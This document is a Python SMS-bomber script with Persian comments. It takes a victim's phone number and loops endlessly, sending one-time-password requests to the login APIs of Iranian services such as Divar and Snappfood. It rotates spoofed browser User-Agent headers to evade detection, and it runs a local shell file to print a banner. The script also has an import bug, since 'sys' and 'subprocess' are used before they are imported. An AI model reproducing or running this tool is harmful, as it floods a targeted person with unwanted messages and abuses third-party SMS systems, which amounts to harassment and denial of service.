import requests
import random
import time
import os

# تابع برای نصب خودکار کتابخانه ها
def install_dependencies():
    packages = ["requests"] # لیست کتابخانه هایی که نیاز داری
    for package in packages:
        try:
            __import__(package)
        except ImportError:
            print(f"[+] Installing {package}...")
            subprocess.check_call([sys.executable, "-m", "pip", "install", package])
            print(f"[-] {package} installed successfully.")

# اجرای تابع نصب
install_dependencies()
#بنر 
def get_banner_from_file(filename="final.sh"):
    # اگر فایل شل است، بهتر است آن را اجرا کنی تا خروجی بگیرد
    import subprocess
    try:
        result = subprocess.run(["bash", filename], capture_output=True, text=True)
        return result.stdout
    except FileNotFoundError:
        return ""

# اجرای بنر
print(get_banner_from_file())


namber = input("Enter Your Phone namber (0) : ")
print("wait ....")
delay = float(input("Enter Delay Time (seconds): "))
print("Under reviw ...")
url_snap = "https://oauth-passenger.snapp.site/v3/mutotp"
url_devar = "https://api.divar.ir/v8/auth/open-initiate-page"
url_snapf = "https://user.snappfood.ir/v1/auth/otp/send"
#url_she =  "https://www.sheypoor.com/api/v10.0.0/auth/send"

print ("Locating site ...")

json_snap = {"cellphone":"+98" + namber}
json_devar= {"value":"0" + namber}
json_snapf = {"mobile_number":namber}
#json_she = {"username": "0" + namber}

print("Verification of number ....")

HEADERS = [
    {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36 Edg/90.0.818.66",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    },
    {
        "User-Agent": "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    }
]

while True:

    random_head = random.choice(HEADERS)

    #req = requests.post(url=url_snap,json=json_snap,headers=random_head)
    req = requests.post(url=url_devar,json=json_devar,headers=random_head)
    #req = requests.post(url=url_she,json=json_she,headers=random_head)
    req = requests.post(url=url_snapf,json=json_snapf,headers=random_head)

    print(req)
    print("(:")
    #print(req.json())
    
    time.sleep(delay)
